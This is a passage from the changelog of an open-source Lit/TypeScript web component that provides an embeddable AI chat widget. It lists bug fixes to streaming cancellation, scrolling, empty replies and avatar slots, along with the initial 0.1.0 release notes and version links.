- **`--ai-chat-bubble-padding` default tightened** from `10px 14px` to
  `4px 14px`; slightly more space below the name/timestamp row.

### Fixed

- **Streaming could become unstoppable.** Starting a new chat (or a new send)
  while a reply was still streaming orphaned the in-flight request's abort
  controller, so the Stop button and Esc no longer cancelled the new stream.
  Each send now owns its controller and cleanup is guarded accordingly.
- **Auto-scroll fought the user.** Slowly scrolling up during streaming jittered
  the view back down. Scroll pinning was rewritten around an
  `IntersectionObserver` plus a direct scroll-direction check, eliminating the
  jitter while still auto-following new content and re-pinning at the bottom.
- **`ai-chat:message` fired for empty replies**, causing consumers who persist on
  that event to save blank turns. It now fires only when the reply has content.
- **Empty replies left a blank "ghost" bubble.** They now show the
  `emptyResponse` placeholder.
- **Code-block language label** showed `text` for languages the bundled
  highlighter doesn't know (e.g. `mermaid`); it now keeps the fence's own tag.
- **New-chat kept a half-typed draft** in the composer; `clear()` now resets it.
- **Markdown tables crushed their columns on narrow screens**; they now keep
  their natural width and scroll horizontally instead.
- **Esc didn't stop a stream after clicking the message area.** The stop-on-Esc
  listener now lives on `document`, so it works regardless of focus (still only
  acting on a widget that is actively streaming).
- **Avatars never appeared, even when slotted.** The column's visibility was
  driven by a CSS `:has(slot > *)` rule, which can never match — content assigned
  to a slot is projected, not parented into it. Slot occupancy is now detected
  properly, so `assistant-avatar` / `user-avatar` work as documented.
- **An empty chat showed a phantom scrollbar**, caused by the full-height empty
  state plus the bottom scroll sentinel overflowing the container.

## [0.1.0] - 2026-07-13

Initial public release.

- Framework-agnostic `<ai-chat>` Web Component (Lit + TypeScript), usable in
  React, Angular, Vue, Svelte, and plain HTML.
- Token-by-token streaming with a stop button and jump-to-latest.
- Markdown rendering with syntax-highlighted code blocks and copy buttons;
  output sanitized with DOMPurify.
- Pluggable transports: OpenAI-compatible, Anthropic, and a custom
  `functionAdapter` for server-backed (key-on-server) setups.
- Full CSS-variable theming, `auto`/`light`/`dark` themes, sender names,
  timestamps, avatars, and complete label/i18n overrides.
- Optional header, New-chat button, retry-on-failure, and a history sidebar
  shell (consumer owns storage).
- Accessibility: ARIA live region, keyboard support, reduced-motion.
- Licensed under MPL-2.0.

[Unreleased]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.7.3...HEAD
[0.7.3]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.7.2...v0.7.3
[0.7.2]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.7.1...v0.7.2
[0.7.1]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.7.0...v0.7.1
[0.7.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.6.0...v0.7.0
[0.6.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.5.0...v0.6.0
[0.5.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.4.0...v0.5.0
[0.4.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.3.0...v0.4.0
[0.3.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.2.0...v0.3.0
[0.2.0]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.1.5...v0.2.0
[0.1.5]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.1.3...v0.1.5
[0.1.3]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.1.2...v0.1.3
[0.1.2]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.1.1...v0.1.2
[0.1.1]: https://github.com/MahmoudSr/ai-chat-element/compare/v0.1.0...v0.1.1
[0.1.0]: https://github.com/MahmoudSr/ai-chat-element/releases/tag/v0.1.0
